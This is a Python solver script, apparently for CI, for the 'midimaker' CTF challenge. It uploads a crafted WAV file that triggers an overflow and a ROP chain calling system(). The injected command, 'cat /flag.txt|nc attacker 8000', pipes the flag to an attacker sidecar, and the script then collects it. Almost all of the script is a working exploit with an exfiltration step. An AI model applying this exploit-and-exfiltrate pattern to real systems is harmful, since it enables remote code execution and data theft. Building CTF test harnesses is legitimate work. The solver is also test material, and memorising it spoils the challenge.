#!/usr/bin/env python3
"""CI solver for midimaker (Midnight Sun Quals 2020).

The web service runs converter.bin on an uploaded WAV; a crafted WAV
corrupts a vtable and pivots into a ROP chain that calls system() on a
command held in the sample buffer. We reuse the author's exploit.wav (its
gadget addresses match the shipped prebuilt converter) and keep the
original out-of-band exfil shape, only re-pointing it: instead of the
author's dead external host, the flag is piped to the `attacker` sidecar,
which the solver then reads back.

The command bytes double as FFT input that triggers the overflow, so the
command has to stay byte-for-byte what still fires it; this one does.
"""
import socket
import sys
import threading
import time

import requests

ATTACKER_HOST = "attacker"
ATTACKER_PORT = 8000
SAMPLES_START = 0x2C
CMD_OFFSET = SAMPLES_START + 1000  # frame_buffer+1000, where the ROP points rdi

cmd = b"cat /flag.txt|nc %s %d\x00" % (ATTACKER_HOST.encode(), ATTACKER_PORT)
wav = bytearray(open("exploit.wav", "rb").read())
wav[CMD_OFFSET:CMD_OFFSET + len(cmd)] = cmd  # keep overall length

url = sys.argv[1] if len(sys.argv) > 1 else "http://target:80/"


def fire():
    # The hijacked converter blocks in system() while nc runs, so this POST
    # never returns normally; we only care that it reaches the server.
    try:
        requests.post(url, files={"input": ("x.wav", bytes(wav), "audio/wav")}, timeout=10)
    except requests.RequestException:
        pass


def collect():
    s = socket.create_connection((ATTACKER_HOST, ATTACKER_PORT), timeout=3)
    s.sendall(b"GET /collect HTTP/1.0\r\n\r\n")
    data = b""
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
    s.close()
    return data.split(b"\r\n\r\n", 1)[-1]


for _ in range(5):
    threading.Thread(target=fire, daemon=True).start()
    for _ in range(10):
        time.sleep(1)
        try:
            body = collect()
        except OSError:
            continue
        if b"midnight{" in body:
            sys.stdout.write(body.decode("latin1") + "\n")
            sys.exit(0)

sys.stderr.write("flag not captured\n")
sys.exit(1)
